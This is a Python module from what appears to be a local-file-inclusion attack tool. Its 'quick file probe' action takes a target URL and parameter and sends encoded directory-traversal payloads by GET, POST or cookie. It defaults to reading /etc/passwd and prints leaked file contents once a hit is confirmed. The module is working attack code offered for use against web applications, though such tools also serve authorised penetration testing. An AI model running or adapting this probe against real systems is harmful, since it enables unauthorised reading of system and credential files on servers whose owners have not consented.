from __future__ import annotations

from . import scan_settings
from .banner import show_banner
from .colour_design_system import C, CONF_COL, SEV_COL, color, pause, _err, _hit, _info, _warn
from .detection_engine import _detect, _extract_lines
from .http_engine import _cookie, _get, _post, _session
from .input_helpers import _ask
from .optional_deps import HAVE_REQ
from .path_library import PATHS
from .payload_generators import _gen_traversal


def action_quick():
    show_banner()
    print(color("  ┌─ QUICK FILE PROBE", C.YELLOW + C.BOLD))
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url   = _ask("Target URL", "http://target.com/page.php?file=x")
    param = _ask("Parameter", "file")

    print(f"  {color('[1]', C.GREEN)} GET  "
          f"  {color('[2]', C.GREEN)} POST  "
          f"  {color('[3]', C.GREEN)} Cookie")
    method = {"1": "GET", "2": "POST", "3": "COOKIE"
              }.get(_ask("Method", "1"), "GET")

    path = _ask("File path to read", "/etc/passwd")
    print()
    _info(f"Probing {color(path, C.YELLOW)} …")
    print()

    inject   = {"GET": _get, "POST": _post,
                "COOKIE": _cookie}.get(method, _get)
    session  = _session()
    payloads = _gen_traversal(
        path, scan_settings.MAX_TRAVERSE,
        ["plain", "url", "double", "null", "win"])
    kw = next((p[2] for p in PATHS
               if p[0] == path and p[2]), "")
    found = False

    for pl, variant in payloads:
        resp = inject(session, url, param, pl)
        confirmed, sev, conf, mkw, snip = _detect(resp, kw, 0)
        if confirmed:
            sev_c  = SEV_COL.get(sev, C.DIM)
            conf_c = CONF_COL.get(conf, C.DIM)
            print(color("  ███  VULNERABLE  ███", C.RED + C.BOLD))
            print()
            _hit("Severity",   sev,  sev_c)
            _hit("Confidence", conf, conf_c)
            _hit("Variant",    variant)
            _hit("Payload",    pl[:60])
            _hit("Keyword",    mkw)
            print()
            print(color("  ┌─ FILE CONTENT PREVIEW", C.YELLOW + C.BOLD))
            preview = _extract_lines(snip, 20)
            for line in preview.splitlines():
                print(f"    {color(line, C.DIM)}")
            found = True
            break

    if not found:
        _warn("Not confirmed via this path.")
        _info("Try Full LFI Scan with more encodings.")
    pause()
